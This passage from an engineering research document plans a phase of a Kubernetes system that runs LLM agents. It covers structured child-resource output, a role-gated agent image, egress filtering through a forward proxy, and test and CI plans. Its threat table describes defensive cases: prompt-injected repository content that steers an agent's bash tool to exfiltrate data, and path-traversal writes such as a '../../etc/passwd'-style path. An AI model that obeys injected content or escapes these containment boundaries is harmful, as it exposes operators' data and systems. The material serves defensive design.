    children: list[ChildCRDSpec] = pydantic.Field(default_factory=list)
```

### Orchestrator-declared, never-model-chosen command (D-08's bash tool precedent)
```python
# Source: cmd/tide-langgraph-verifier/verifier/tools.py:155-215 (verbatim pattern
# to copy for any new allowlisted-bash tool this phase adds)
@tool
def run_gate_command(command: str | None = None) -> str:
    del command  # SECURITY: model-supplied value, always discarded — never executed
    gate_command = os.environ.get(GATE_COMMAND_ENV, "")
    if not gate_command:
        return "exit_code=1\n...refusing to run a gate command"
    # subprocess.run(gate_command, shell=True, cwd=worktree_dir, timeout=..., check=False)
```

### Existing reduce=judge dispatch (the literal mechanism SC3 rides)
```go
// Source: internal/controller/task_controller.go:2854-2886 buildReduceEnvelopeIn,
// :2896-2920 dispatchTidepoolJudge (grep-confirmed 2026-07-24)
envIn := pkgdispatch.EnvelopeIn{
    Role:  "reduce",
    Level: "task",
    Reduce: &pkgdispatch.ReduceDispatchContext{
        Siblings:   rows, // name/branch/status/verdict per sibling — refs, never blobs
        MinSuccess: task.Spec.Tidepool.Reduce.MinSuccess,
        Strategy:   task.Spec.Tidepool.Reduce.Strategy, // "judge" dispatches a normal Job
    },
}
// Dispatches via the SAME Job path an ordinary Task executor uses (JobKindExecutor) —
// only Role/prompt-source data differs. No new dispatch machinery needed for SC3.
```

## State of the Art

| Old Approach | Current Approach | When Changed | Impact |
|--------------|------------------|---------------|--------|
| Prompt-and-parse child-CRD emission (`readChildCRDs` scanning `children/*.json` files the CLI wrote via its own Write tool) | Schema-constrained structured output (`ToolStrategy(ChildCRDEmission)`) for LangGraph-authored levels | This phase (MIG-02) | Closes the Phase-10 malformed-child cascade class for LangGraph-authored levels; the CLI-authored path is explicitly UNCHANGED (mixed-fleet requirement, SC1) — this is an additive new path, not a replacement of the old one. |
| Two separate images (`tide-claude-subagent` CLI, `tide-langgraph-verifier` read-only) | One role-gated image, `Role` selects tool set | This phase (D-09, delivering Phase 54's named intent) | Chart image keys collapse; a single Dockerfile/pin-set to maintain for all LangGraph-runtime dispatches (verifier + all 4 planner rungs once fully promoted). |
| No dispatch-pod egress control at all (verified: zero NetworkPolicy exists for subagent/verifier/planner pods today) | Per-dispatch-class `allowed_hosts` + forward-proxy egress gateway | This phase (D-10) | First network-layer security boundary beyond credproxy's LLM-call-only scope; specifically closes the "write-capable image + prompt-injected repo content + arbitrary bash" exfiltration risk this phase itself introduces. |

**Deprecated/outdated:**
- Nothing in this phase deprecates an existing shipped mechanism outright — the CLI planner path stays fully live and dispatchable throughout the rung ladder (mixed fleets, SC1); only per-rung `Levels.<level>.Image` config flips after promotion, and D-05 explicitly requires all four to flip by phase close.

## Assumptions Log

| # | Claim | Section | Risk if Wrong |
|---|-------|---------|---------------|
| A1 | httpx (underlying `langchain-anthropic`/`langchain-openai`/`anthropic` SDK transport) honors standard `HTTPS_PROXY`/`NO_PROXY` env vars by default (`trust_env=True`) for the D-10 forward-proxy design | D-10 / Architecture Patterns | If httpx's `trust_env` is disabled anywhere in the pinned SDK chain, LLM-bound traffic would bypass the proxy silently — though this is moot for the credproxy-routed LLM call itself (already localhost-bound), it matters if any tool's HTTP calls (not just bash subprocess) need proxying. Verify with a live request through the proxy before relying on it in a plan task. |
| A2 | A Squid-class forward-proxy (rather than a custom minimal proxy) is the right default recommendation for D-10 | Standard Stack / Don't Hand-Roll | This is drawn from general industry pattern search (WebSearch), not from this project's own prior art (no existing proxy exists here to confirm against) — flagged `[ASSUMED]`. The exact proxy image/config is explicitly Claude's Discretion in CONTEXT.md; treat this as a starting recommendation, not a locked choice. |
| A3 | `datamodel-code-generator`'s default handling of `x-kubernetes-preserve-unknown-fields` (silently ignored, no explicit test run against this repo's actual CRD YAML) will produce a usable model for any `RawExtension`-shaped field encountered in Milestone/Phase/Plan/Task specs | D-12 / Pattern 4 | Context7 docs confirm generic unknown-key tolerance but no test was run against this repo's actual CRD YAML during research (no live `datamodel-codegen` invocation against `config/crd/bases/*.yaml` was performed this session). Verify with a real spike run in Wave 0 before committing to the codegen approach across all four CRD kinds. |

**If this table is empty:** N/A — see above.

## Open Questions

1. **(RESOLVED — plan 57-06)** **Does the shadow-pair floor judge need bounded artifact reads, or does it stay zero-tool like the existing `task_reduce.tmpl`?**
   - **Resolution:** the recommendation below was adopted. Plan 57-06 Task 1 registers a `"reduce"` entry in `ROLE_REGISTRY` with an EMPTY tool list and `ToolStrategy(GateDecision)`, and plan 57-04 authors a NEW floor-semantics verdict template rather than reusing `system_verifier.tmpl`'s comparative wording. Extending to a bounded `children/*.json` read stays a later decision, gated on the cheap-tier iteration laps in plan 57-14.
   - What we know: Phase 56's `reduce.Strategy=judge` template (`task_reduce.tmpl`, verified) is explicitly zero-tool/zero-worktree by design ("D-06: the reducer receives refs, never blobs") — sufficient for "pick a winner among interchangeable attempts" where a bounded verdict-summary table is enough signal. D-03 says the floor judge must assess "valid schema-constrained children, faithful decomposition, no catastrophic regression" and that "both artifacts attached" at the SYS-01 park is where the human does deep review.
   - What's unclear: Whether "faithful decomposition" is judgeable from a bounded sibling-status table alone, or whether the automated judge needs at least a bounded read of each sibling's `children/*.json` (D-14's persisted artifact — small, structured, NOT a full git diff) to render a meaningful automated floor verdict.
   - Recommendation: Start with the zero-tool shape (reuse `task_reduce.tmpl`'s pattern, extended with a NEW floor-semantics verdict template — the existing `system_verifier.tmpl`'s "meets or improves on baseline" wording is explicitly the WRONG semantic per D-04 and must not be reused verbatim). If the cheap-tier iteration laps (D-07) show the judge routinely can't distinguish a valid-but-empty decomposition from a faithful one using only the sibling table, extend to a bounded `children/*.json` read (both siblings' PVC paths) — NOT full git worktree/`git_read` access, which would reopen the "refs never blobs" boundary Phase 56 deliberately drew.

2. **(RESOLVED — plan 57-05)** **What forward-proxy image ships for D-10, and does it live in this repo's Docker build lineage or as an external chart dependency?**
   - **Resolution:** the recommendation below was adopted. Plan 57-05 authors a thin project-owned Squid image (`images/tide-egress-proxy/Dockerfile` + `entrypoint.sh` + `squid.conf.tmpl`), wired into `make docker-build-egress-proxy` and the `release.yaml` build matrix so digest-pinning and the release image-coverage guardrail apply uniformly. Plan 57-09 templates its ACL from `subagent.egress.classes.<class>.allowedHosts`; plan 57-12 proves the boundary live on kind.
   - What we know: Squid is the externally-verified standard pattern; no existing precedent in this repo to anchor a specific choice.
   - What's unclear: Whether the planner should author a thin custom Dockerfile (mirroring the project's existing multi-stage Dockerfile precedents) wrapping a pinned Squid base image with a config-templated ACL, or reference an existing published Squid image directly from the chart (simpler, but loses the project's digest-pinning discipline unless carefully chosen).
   - Recommendation: Author a thin project-owned Dockerfile (mirrors `cmd/tide-langgraph-verifier/Dockerfile`'s pinned-base-image discipline), templating the ACL from `subagent.egress.<class>.allowedHosts`-shaped chart values — keeps digest-pinning and the release-matrix image-coverage gate (v1.0.4's release guardrail) applicable uniformly.

## Environment Availability

| Dependency | Required By | Available | Version | Fallback |
|------------|------------|-----------|---------|----------|
| Python 3.13 | Codegen script, image build | ✓ (local dev machine + pinned `python:3.13-slim-bookworm` base image) | 3.13.0 (local) / pinned digest (image) | — |
| `datamodel-code-generator` | D-12 codegen | ✓ (installed + slopcheck OK this session) | 0.71.0 | — |
| `slopcheck` | Package legitimacy gate | ✓ (asdf shim found) | — | — |
| kind | Live billable proof per rung (D-07) | Not probed this session — STATE.md confirms "no kind clusters currently up," stand up fresh per the constrained-VM recipe | — | Constrained-VM recipe from CLAUDE.md Operating Notes (delete → recreate → pre-warm, one heavy run at a time). |
| A forward-proxy container image (Squid or equivalent) | D-10 | Selected: project-owned Squid image, authored by plan 57-05 | pinned base digest, set at authoring time | Resolved — see Open Question 2. |

**Missing dependencies with no fallback:** none identified — kind cluster absence has a documented, already-proven recipe (used successfully through Phases 54–56).

**Missing dependencies with fallback:** none remaining — forward-proxy image selection (Open Question 2) is resolved by plan 57-05.

## Validation Architecture

### Test Framework
| Property | Value |
|----------|-------|
| Go framework | Ginkgo v2.28 + Gomega (envtest, Layer A) + plain `testing` (Layer B, kind) |
| Python framework | pytest 9.1.1 (pinned, `requirements-dev.in`), `testpaths = ["verifier/tests"]` |
| Config files | `internal/systemloop/suite_test.go` (envtest bootstrap, existing); `cmd/tide-langgraph-verifier/pyproject.toml` (existing) |
| Quick run command | `go test ./internal/reporter/... ./internal/systemloop/... ./internal/controller/...` (Go); `cd cmd/tide-langgraph-verifier && python -m pytest verifier/tests/` (Python) |
| Full suite command | `make test` (Layer A envtest) + `make test-int` (Layer B kind, NO_FLAKE_TOLERANCE per CLAUDE.md) |

### Phase Requirements → Test Map
| Req ID | Behavior | Test Type | Automated Command | File Exists? |
|--------|----------|-----------|--------------------|-------------|
| MIG-01 SC1 | Write-capable image commits deterministically post-loop with fixed agent identity | Python unit | `pytest verifier/tests/test_commit.py -x` | ❌ Wave 0 (new file; mirrors existing `test_envelope.py` conventions) |
| MIG-01 SC1 | Unified role-gated image dispatches through unchanged `pkg/dispatch.Subagent` seam | Go envtest | `go test ./internal/controller/... -run TestPlannerDispatch` | ✅ existing planner dispatch tests cover the seam; extend, don't replace |
| MIG-02 SC1 | `ChildCRDEmission` structured output round-trips a valid `ChildCRDSpec` list matching `ChildKindAllowlist` | Python unit | `pytest verifier/tests/test_childcrd.py -x` | ❌ Wave 0 (new file) |
| MIG-02 SC1 | CLI-authored reporter path stays byte-identical (`MaterializeChildCRDs` unchanged for CLI-sourced children) | Go envtest | `go test ./internal/reporter/... -run TestMaterializeChildCRDs` | ✅ `internal/reporter/materialize_test.go` (existing — extend with a "LangGraph-sourced children produce identical materialized CRs" case, don't fork the test file) |
| MIG-02 (D-13) | Structured-output miss routes through bounded re-emit, `Failed` on exhaustion | Go envtest + Python unit | `go test ./internal/controller/... -run TestPlannerReEmit` (new); `pytest verifier/tests/test_agent.py -k structured_response_unset` | ❌ Wave 0 both sides |
| D-11 | Verify-role dispatch cannot instantiate a write tool | Python unit | `pytest verifier/tests/test_agent.py -k fail_closed_registry` | ❌ Wave 0 (the "ships with a test proving..." requirement from D-11 itself) |
| D-01/SC3 | `ExpandTidepool` applies per-sibling image override | Go envtest | `go test ./internal/reporter/... -run TestExpandTidepool` | ✅ `internal/reporter/materialize_test.go:657` (`TestMaterializeChildCRDsTidepoolExpansion` — extend, existing coverage confirms the file/pattern) |
| MIG-04/SC2 | Floor-verdict judge template produces `GateDecision` with floor (not comparative) semantics | Python unit + Go template test | `pytest verifier/tests/test_verdict.py -k floor_semantics`; Go template render test mirroring `internal/systemloop/evaluator_prompt_test.go` | ❌ Wave 0 both sides (new template variant) |
| MIG-04/SC2 | Promotion applies `PromotionTarget{Level:"milestone"\|"phase"\|"plan"\|"task", Field:"image"}` per rung, with rollback | Go envtest | `go test ./internal/systemloop/... -run TestApplyPromotion` and `TestApplyRollback` | ✅ `internal/systemloop/promotion_test.go` (existing, Phase 55 — confirms zero schema change needed, per Pitfall 4) |
| D-10 | Egress deny-all + proxy allowlist blocks an unlisted host, allows a listed one | kind integration (Layer B) | new `test/integration/kind/egress_policy_test.go` | ❌ Wave 0 (genuinely new infra — needs a live cluster with the NetworkPolicy + proxy deployed) |
| SC1-SC3 all | Live billable proof per rung (D-07) — real shadow-pair on production tier, attached to verification record | Live kind + billable | Manual/checkpoint, per constrained-VM recipe | N/A — this is the `checkpoint:human-verify` live-proof pattern used in Phases 55/56, not a CI-automatable test |

### Sampling Rate
- **Per task commit:** Python — `pytest verifier/tests/ -x` (fast, no cluster). Go — `go test ./internal/reporter/... ./internal/systemloop/... -run <targeted>`.
- **Per wave merge:** `make test` (Layer A envtest, full).
- **Phase gate:** `make test-int` (Layer B kind) full green before `/gsd:verify-work` — **read `MAKE_EXIT` explicitly and grep `^--- FAIL|^FAIL\s`**, per CLAUDE.md's standing lesson that Ginkgo-green ≠ `make test-int` exit 0 when plain go-tests (like `examples_image_pin_test.go`) are bundled in the same package.

### Wave 0 Gaps
- [ ] `cmd/tide-langgraph-verifier/verifier/tests/test_childcrd.py` — covers MIG-02 structured-output round-trip + Kind allowlist enforcement
- [ ] `cmd/tide-langgraph-verifier/verifier/tests/test_commit.py` — covers MIG-01's deterministic post-loop commit wrapper (identity resolution, empty-diff no-op)
- [ ] A Go test extending `internal/controller/*_controller_test.go` for the D-13 bounded-re-emit-on-structured-output-miss path (level=plan first, per D-06 bottom-up order)
- [ ] `test/integration/kind/egress_policy_test.go` — the ONLY genuinely new kind-integration test file this phase needs; everything else extends existing Go test files
- [ ] A Go template-render test for the new floor-semantics judge template variant, mirroring `internal/systemloop/evaluator_prompt_test.go`'s existing pattern for `system_verifier.tmpl`
- [ ] Wire `make lint` into this phase's own verification loop (see CI Gates below) — currently NOT invoked anywhere in `.github/workflows/*.yaml`

### CI Gates Not Run by Standard GSD Phase Verification (confirmed, 2026-07-24)
Per the standing v1.0.8/v1.0.9 lesson (STATE.md), these were independently re-verified this session:
- **`make lint`** (golangci-lint + import firewalls, `Makefile:291-292`) — **confirmed NOT invoked anywhere in `.github/workflows/ci.yaml` or `release.yaml`**. CI instead runs `make tide-lint` (TIDE's custom analyzers, a DIFFERENT, narrower target — `Makefile:572-574`) via the "verify import firewall" step. This is a genuine, currently-unclosed gap, not merely an "unrun-by-GSD" item — a plan in this phase should wire `make lint` into either CI or this phase's own verification loop.
- **`make verify-dashboard-freshness`** (`Makefile:335-336`) — confirmed present in both `ci.yaml:120` and `release.yaml:115`, but is its own separate target, never implicitly run by `make test`/`make test-int`. Irrelevant to this phase's own file changes (no dashboard/embed changes expected) but still worth a no-op confirmation in verification.
- **`test/integration/kind/examples_image_pin_test.go`** (confirmed exists, plain go-test in the `kind_integration` package) — bundled into `make test-int` Layer B, which requires a live kind cluster; not run by lighter-weight `make test` (Layer A envtest only). This phase's image-key collapse (D-09) and any new example/sample Project YAML touching subagent image refs should re-run this specific test file explicitly, since it exists precisely to catch a stale image-tag-vs-appVersion mismatch (the v1.0.7-rc.1 precedent it documents in its own header comment).

## Security Domain

### Applicable ASVS Categories

| ASVS Category | Applies | Standard Control |
|---------------|---------|-----------------|
| V2 Authentication | no | No new auth surface — envelope `Role`/signed token model unchanged. |
| V3 Session Management | no | N/A — stateless per-dispatch Jobs, unchanged. |
| V4 Access Control | yes | Role-gated tool registry (D-11), fail-closed on unknown Role; `ChildKindAllowlist` (unchanged, 3-mirror defense-in-depth) as the K8s-object-creation access-control gate. |
| V5 Input Validation | yes | `ToolStrategy`-enforced Pydantic schema on all structured output (`ChildCRDEmission`); `Kind` field as a closed `Literal` enum, not a free string. |
| V6 Cryptography | no | credproxy TLS/HMAC machinery unchanged this phase — no new crypto surface. |
| V12 (File/Resource) | yes | `write_file`/`edit_file` MUST confine writes to the worktree directory (mirroring `git_read`'s `_worktree_dir()` resolution and `FORBIDDEN_GIT_OPTIONS` confinement-escape guard pattern) — path traversal (`../../etc/passwd`-style) is the direct analog of the git-option-injection guard already proven in `tools.py`. |

### Known Threat Patterns for this stack

| Pattern | STRIDE | Standard Mitigation |
|---------|--------|---------------------|
| Prompt-injected repo content instructs the agent to exfiltrate data via an arbitrary outbound HTTP/DNS request from the bash tool | Tampering / Information Disclosure | D-10's deny-all-except-proxy NetworkPolicy + hostname-ACL forward-proxy — this is precisely the threat class the phase goal names ("a write-capable image that reads untrusted repo content and holds commit capability is the path it exists for"). |
| A write-capable planner emits a `ChildCRDSpec` with `Kind` outside the 5-value allowlist, attempting to smuggle an unintended K8s object type into materialization | Elevation of Privilege (T-308, already-registered threat) | Unchanged: `ChildKindAllowlist` enforced at `MaterializeChildCRDs` (controller-side, authoritative) AND now additionally structurally impossible at the LLM layer if `Kind` is typed as `Literal["Milestone","Phase","Plan","Task","Wave"]` in the generated Pydantic schema (defense-in-depth layer added, not a replacement). |
| `write_file`/`edit_file` path argument escapes the worktree (`../../workspace/envelopes/<other-task-uid>/`) | Tampering | Explicit path-confinement check before any filesystem write — resolve the target path, verify it is a descendant of `_worktree_dir()`, reject otherwise (mirrors `git_read`'s `FORBIDDEN_GIT_OPTIONS` confinement-escape discipline, applied to filesystem paths instead of git flags). |
| A commit authored with a model-influenced identity (name/email) misrepresents provenance | Repudiation | D-08/MIG-01: identity is ALWAYS env-sourced (`TIDE_AGENT_NAME`/`TIDE_AGENT_EMAIL`), never model-suppliable — enforced by making the commit step non-agentic entirely (Pattern 2), not merely by convention. |
| The unified image's Role registry has a bug that grants write tools to a `Role="verifier"` dispatch | Elevation of Privilege | D-11's own stated mitigation: a test proving a verify-role dispatch cannot instantiate a write tool, PLUS the existing structural layers (ReadOnly PVC mount, credential omission) that stay load-bearing beneath the registry — a registry bug alone still cannot write, per D-11's explicit design intent. |

## Sources

### Primary (HIGH confidence)
- Context7 `/koxudaxi/datamodel-code-generator` — CLI flags, `--check` drift mode, multi-file input, JSON Schema extraction pattern, `x-*` extension handling.
- Context7 `/websites/langchain_oss` — `ToolStrategy` union/list schema support, `handle_errors` retry semantics.
- This repository, grep-verified 2026-07-24: `pkg/dispatch/childcrd.go`, `pkg/dispatch/envelope.go`, `internal/subagent/anthropic/subagent.go`, `internal/reporter/materialize.go`, `cmd/tide-reporter/main.go`, `cmd/tide-langgraph-verifier/verifier/{agent,tools,envelope,verdict}.py`, `cmd/tide-langgraph-verifier/{Dockerfile,requirements.in,requirements-dev.in,pyproject.toml}`, `api/v1alpha3/{project_types,task_types,system_candidate_types,system_experiment_types}.go`, `internal/systemloop/{promotion,experiment_controller}.go`, `internal/controller/{dispatch_helpers,task_controller}.go`, `internal/dispatch/podjob/{caps,jobspec}.go`, `internal/harness/commit.go`, `pkg/git/identity.go`, `internal/subagent/common/prompt_templates.go` + `templates/{system_verifier,task_reduce}.tmpl`, `config/crd/bases/tideproject.k8s_phases.yaml`, `config/network-policy/*.yaml`, `charts/tide/values.yaml`, `Makefile`, `.github/workflows/{ci,release}.yaml`.
- `pip index versions datamodel-code-generator` (live PyPI query, 2026-07-24) — 0.71.0 confirmed current.
- `slopcheck install datamodel-code-generator --ecosystem pypi` (live, 2026-07-24) — `[OK]`.

### Secondary (MEDIUM confidence)
- WebSearch, cross-verified across 5+ independent sources (network-policy-api.sigs.k8s.io NPEP-133, GCP docs, AWS network-policy-agent issue tracker, Cilium docs, multiple vendor blogs) — stock K8s NetworkPolicy's L3/L4-only, no-FQDN limitation. Consistent across every source; treated as HIGH confidence despite WebSearch origin due to unanimous, official-source (network-policy-api.sigs.k8s.io, docs.cloud.google.com) corroboration.

### Tertiary (LOW confidence)
- WebSearch on Squid-forward-proxy-as-K8s-egress-gateway pattern (Qovery, UBOS, oneuptime blog posts) — general industry pattern, not verified against any TIDE-specific prior art (none exists). Flagged `[ASSUMED]` in the Assumptions Log (A2); the specific proxy choice is explicitly Claude's Discretion per CONTEXT.md.

## Metadata

**Confidence breakdown:**
- Standard stack: HIGH — `datamodel-code-generator` verified via Context7 + live PyPI + slopcheck; all LangChain/langgraph versions already pinned and proven live in this repo.
- Architecture: HIGH — every pattern this phase needs (structured output, tool allowlisting, fan-out/reduce, promotion machinery) has a grep-confirmed live precedent in this exact codebase; the two canonical-reference corrections (file location, NetworkPolicy non-existence) were caught by verification and are now accurate.
- Pitfalls: MEDIUM-HIGH — Pitfalls 1/3/4 are grep-verified against live code; Pitfall 2 (NetworkPolicy hostname limitation) is externally verified HIGH confidence; the exact forward-proxy implementation choice (D-10) remains genuinely open (Open Question 2) since no prior art exists in this repo to anchor it.

**Research date:** 2026-07-24
**Valid until:** 30 days (stable domain — CRD schemas, LangChain pinned versions, and K8s NetworkPolicy semantics do not move fast; re-verify `datamodel-code-generator` version and LangChain pins if planning is delayed past 2026-08-24).
